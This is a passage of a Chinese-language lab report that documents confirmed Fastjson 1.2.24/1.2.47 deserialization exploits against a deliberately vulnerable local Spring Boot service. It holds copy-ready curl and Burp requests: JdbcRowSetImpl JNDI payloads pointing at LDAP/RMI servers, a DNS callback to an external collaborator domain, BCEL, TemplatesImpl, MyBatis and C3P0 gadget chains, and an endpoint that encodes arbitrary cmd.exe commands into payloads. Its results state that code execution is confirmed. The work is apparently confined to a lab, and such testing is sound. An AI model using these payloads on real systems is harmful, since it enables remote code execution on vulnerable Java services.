  - 已验证证明内容：`FASTJSON_V147_MYBATIS_SINGLE_PROOF_20260710`。

### POC-08：1.2.47 C3P0 二次反序列化

- 适用版本：`Fastjson <= 1.2.47`
- 依赖条件：`c3p0:0.9.5.4`，当前 payload 内部使用 TemplatesImpl 字节码。
- 目标接口：`POST /api/parse`
- 完整请求体文件：`src\main\resources\static\payloads\v147-c3p0-real.json`
- Payload 生成器：`poc-temp\C3p0PayloadGen.java`
- 可复制 curl：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<LEGACY_PROJECT_ROOT>\src\main\resources\static\payloads\v147-c3p0-real.json" http://127.0.0.1:7070/api/parse
```

- POC 结构摘要：
  - 先用 `java.lang.Class` 缓存 `com.mchange.v2.c3p0.WrapperConnectionPoolDataSource`。
  - 再设置 `userOverridesAsString` 为 `HexAsciiSerializedMap:<hex>;`。
  - `<hex>` 内部是序列化后的 TemplatesImpl 触发对象。
- 预期结果：
  - HTTP 响应预期出现 `JSONException: set property error, userOverridesAsString`。
  - 这个错误出现在 C3P0 setter 处理阶段；证明文件写入表示二次反序列化中的字节码已执行。
  - 证明文件应写入 `poc-temp\write\v147-c3p0-proof.txt`。
  - 已验证证明内容：`FASTJSON_V147_C3P0_PROOF_20260710`。

### POC-09：编码工具生成 BCEL / TemplatesImpl Payload

- 目标接口：`POST /api/tools/encode-command`
- 完整请求体文件示例：
  - `poc-temp\tool-request-v147-bcel.json`
  - `poc-temp\tool-request-v147-mybatis-single.json`
  - `poc-temp\tool-request-v147-c3p0.json`
- 请求体格式：

```json
{
  "command": "cmd.exe /c echo <MARKER>><LEGACY_PROJECT_ROOT>\\poc-temp\\write\\<proof-file>.txt",
  "className": "com.vuln.payload.<ClassName>"
}
```

- 预期结果：
  - HTTP 响应 `success=true`。
  - 返回字段包含 `bcel`、`templatesBase64`、`c3p0Hex`、`bcelPayload`、`templatesPayload`、`c3p0Payload`。
  - 这个接口只生成 payload，不执行命令；真正执行发生在对应 Fastjson POC 被发送到 `/api/bcel`、`/api/templates` 或 `/api/parse` 时。

### POC-10：编码工具生成 C3P0 二次反序列化 Payload

- 目标接口：`POST /api/tools/encode-command`
- 完整请求体文件：`poc-temp\tool-request-c3p0-integrated.json`
- 生成后的完整 C3P0 payload 文件：`poc-temp\c3p0-integrated-tool-payload.json`
- 验证接口：`POST /api/parse`
- C3P0 生成流程：
  - 第一步：根据输入命令生成一个继承 `AbstractTranslet` 的 TemplatesImpl 字节码。
  - 第二步：把 TemplatesImpl 对象放入可触发 `toString()` 的 Java 原生序列化对象结构。
  - 第三步：把序列化字节流转成十六进制字符串。
  - 第四步：拼入 `HexAsciiSerializedMap:<hex>;`，作为 `WrapperConnectionPoolDataSource.userOverridesAsString`。
- 预期结果：
  - 编码接口返回 `success=true`，并返回 `c3p0Hex` 和 `c3p0Payload`。
  - 将 `c3p0Payload` 发到 `/api/parse` 后，HTTP 响应预期出现 `JSONException: set property error, userOverridesAsString`。
  - 证明文件应写入 `poc-temp\write\c3p0-integrated-tool-proof.txt`。
  - 已验证证明内容：`FASTJSON_C3P0_INTEGRATED_TOOL_PROOF_20260710`。

## Burp 原始 HTTP 请求包格式

说明：

- 下面请求包可直接复制到 Burp Repeater。
- `Content-Length` 可以让 Burp 自动更新；如果 Burp 没有自动更新，删掉该请求头后发送也可以。
- 超长 BCEL、TemplatesImpl、C3P0 请求体不在正文里重复展开，避免报告难以阅读；Body 请粘贴对应 payload 文件的完整内容。
- 所有 proof 命令只写入 `<LEGACY_PROJECT_ROOT>\poc-temp\write`。

### Burp-01：DNSLog 探测

预期结果：Burp Collaborator 收到包含 `v124-dns-001` 的 DNS 记录；HTTP 响应可能成功，也可能返回 Fastjson 类型转换错误。

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.net.Inet4Address",
  "val": "v124-dns-001.mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com"
}
```

### Burp-02：Fastjson 1.2.24 JdbcRowSetImpl JNDI

预期结果：JNDI/LDAP 服务收到查询；若 JNDI 工具返回执行类，应写入 `poc-temp\write\rce-proof.txt`。

```http
POST /api/jndi HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1389/xinlax","autoCommit":true}
```

### Burp-03：Fastjson 1.2.24 Tomcat JNDI 绕过

预期结果：JNDI 工具收到 RMI lookup `purwss`；接口可能返回 `JSONException: set property error, autoCommit`；证明文件写入 `poc-temp\write\tomcat-bypass-proof.txt`。

```http
POST /api/jndi HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://127.0.0.1:1099/purwss","autoCommit":true}
```

### Burp-04：Fastjson 1.2.24 BCEL BasicDataSource

完整 Body 文件：`src\main\resources\static\payloads\bcel-payload-ref.json`

预期结果：可能返回 `SQLException: Cannot create JDBC driver... for connect URL 'null'`；证明文件写入 `poc-temp\write\bcel-proof.txt`。

```http
POST /api/bcel HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\bcel-payload-ref.json 的完整内容粘贴到这里>
```

### Burp-05：Fastjson 1.2.24 TemplatesImpl

完整 Body 文件：`src\main\resources\static\payloads\v124-templates-real.json`

预期结果：TemplatesImpl 字节码被加载；证明文件写入 `poc-temp\write\encoder-tool-proof.txt`。

```http
POST /api/templates HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v124-templates-real.json 的完整内容粘贴到这里>
```

### Burp-06：Fastjson 1.2.47 BCEL + Class 缓存绕过

完整 Body 文件：`src\main\resources\static\payloads\v147-bcel-real.json`

预期结果：`BasicDataSource#getConnection()` 被 `$ref` 触发；证明文件写入 `poc-temp\write\v147-bcel-proof.txt`。

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-bcel-real.json 的完整内容粘贴到这里>
```

### Burp-07：Fastjson 1.2.47 MyBatis + BCEL 单请求链

完整 Body 文件：`src\main\resources\static\payloads\v147-mybatis-single.json`

预期结果：HTTP 响应通常出现 `SQLException: Error setting driver on UnpooledDataSource` 和 `ClassCastException: $$BCEL$$... cannot be cast to java.sql.Driver`；证明文件写入 `poc-temp\write\v147-mybatis-single-proof.txt`。

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-mybatis-single.json 的完整内容粘贴到这里>
```

### Burp-08：Fastjson 1.2.47 C3P0 二次反序列化

完整 Body 文件：`src\main\resources\static\payloads\v147-c3p0-real.json`

预期结果：HTTP 响应通常出现 `JSONException: set property error, userOverridesAsString`；证明文件写入 `poc-temp\write\v147-c3p0-proof.txt`。

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-c3p0-real.json 的完整内容粘贴到这里>
```

### Burp-09：编码工具生成 BCEL / TemplatesImpl / C3P0 Payload

预期结果：响应 JSON 中 `success=true`，并返回 `bcel`、`templatesBase64`、`c3p0Hex`、`bcelPayload`、`templatesPayload`、`c3p0Payload`。这个接口只生成 payload，不执行命令。

```http
POST /api/tools/encode-command HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "command": "cmd.exe /c echo FASTJSON_TOOL_OK><LEGACY_PROJECT_ROOT>\\poc-temp\\write\\tool-proof.txt",
  "className": "com.vuln.payload.ToolProof"
}
```

### Burp-10：使用编码工具生成的 C3P0 Payload 发包

第一步，请先用 Burp-09 生成 payload，复制响应里的 `c3p0Payload`。

第二步，把 `c3p0Payload` 作为下面请求包的 Body 发送。

预期结果：HTTP 响应通常出现 `JSONException: set property error, userOverridesAsString`；证明文件写入你在 Burp-09 命令里指定的 `poc-temp\write\<proof-file>.txt`。

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 /api/tools/encode-command 响应中的 c3p0Payload 完整粘贴到这里>
```

## Vulnerable Dependency Profile

- Time: 2026-07-10 09:17
- Runtime: `<JDK8_HOME>`
- Start method: Maven `spring-boot:run` with JDK 8
- Process: Java PID `37796`
- File read/write outside project temp: none

### Dependency Alignment

- Spring Boot parent: `2.1.6.RELEASE`
- Spring Framework: `5.1.8.RELEASE`
- Embedded Tomcat: `8.5.42`
- `tomcat-dbcp`: `8.5.42`
- FastJSON: `1.2.24`
- Commons-IO: `2.6`
- Commons-Collections: `3.2.1`
- C3P0: `0.9.5.4`
- MySQL Connector/J: `5.1.47`
- MyBatis: `3.5.5`
- Groovy: `3.0.9`
- AspectJ tools: `1.9.5`

### Runtime Confirmation

- `/api/info`: PASS
- JDK: `1.8.0_191`
- FastJSON: `1.2.24`
- `JdbcRowSetImpl`: available
- `TomcatDBCP`: available
- `BCEL ClassLoader`: available
- Startup log confirmed servlet engine: `Apache Tomcat/8.5.42`

### Reason For Spring Boot Downgrade

- `spring-boot-starter-parent:2.3.12.RELEASE` is incompatible with `tomcat-embed-core:8.5.42`.
- Failure reason: `NoSuchMethodError: org.apache.tomcat.util.modeler.Registry.disableRegistry()V`.
- `spring-boot-starter-parent:2.1.6.RELEASE` starts successfully with Tomcat `8.5.42`.

## FastJSON 1.2.24 Tomcat JNDI High-JDK Bypass

- Time: 2026-07-10 09:20
- Target endpoint: `POST /api/jndi`
- Proxy: Burp `127.0.0.1:8080`
- Runtime: `JDK 1.8.0_191`
- FastJSON: `1.2.24`
- Embedded Tomcat: `8.5.42`
- `tomcat-dbcp`: `8.5.42`
- JNDI tool: `JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar`
- JNDI URL used: `rmi://127.0.0.1:1099/purwss`
- File written:
  - `<LEGACY_PROJECT_ROOT>\poc-temp\write\tomcat-bypass-proof.txt`
- File content:
  - `FASTJSON_TOMCAT_BYPASS_PROOF_20260710`
- Result: CONFIRMED

### Evidence

- JNDI tool logged RMI lookup for `purwss`.
- Tool selected the chain labeled: `JDK whose trustURLCodebase is false and have Tomcat 8+ or SpringBoot 1.2.x+ in classpath`.
- Application log ended with `ClassCastException: javax.el.ELProcessor cannot be cast to javax.sql.DataSource`, which occurs after the JNDI lookup returns the local `ELProcessor` object.
- HTTP response reported FastJSON `JSONException: set property error, autoCommit`; the proof file confirms the command executed before that terminal parse error.

### Safety

- The payload only wrote a proof marker under project `poc-temp\write`.
- No system path, user document, startup path, or source/build file was modified by the payload.

## FastJSON 1.2.24 BCEL RCE Proof

- Time: 2026-07-10 09:23
- Target endpoint: `POST /api/bcel`
- Proxy: Burp `127.0.0.1:8080`
- Runtime: `JDK 1.8.0_191`
- FastJSON: `1.2.24`
- `tomcat-dbcp`: `8.5.42`
- BCEL ClassLoader: available from JDK 8
- Payload files generated under `poc-temp`:
  - `BcelProof.java`
  - `BcelEncoder.java`
  - `bcel-payload-ref.json`
- File written:
  - `<LEGACY_PROJECT_ROOT>\poc-temp\write\bcel-proof.txt`
- File content:
  - `FASTJSON_BCEL_PROOF_20260710`
- Result: CONFIRMED

### Evidence

- First payload parsed but did not trigger `getConnection`, so no file was written.
- Second payload placed `$ref` at top level as `{"trigger":{"$ref":"$.x.connection"}}`.
- HTTP response ended with `SQLException: Cannot create JDBC driver... for connect URL 'null'`.
- The proof file confirms the BCEL class static initializer executed before the JDBC terminal error.

### Safety

- The generated class only writes a marker file under project `poc-temp\write`.
- No system path, user document, startup path, or source/build file was modified by the payload.

## FastJSON 1.2.24 Baseline

- Time: 2026-07-10 00:32
- Target: `http://localhost:7070`
- Proxy: Burp `127.0.0.1:8080`
- Payloads sent: none
- File read/write: none
- Callback/OOB: none

### `/api/info`

- Result: PASS
- FastJSON: `1.2.24`
- JDK: `17.0.12`
- OS: `Windows 11`
- autoType enabled at runtime: `true`
- `JdbcRowSetImpl`: available
- `TomcatDBCP`: available
- `BCEL ClassLoader`: unavailable

### `/`

- Result: PASS
- HTTP status: `200`
- Response size: `35031` bytes
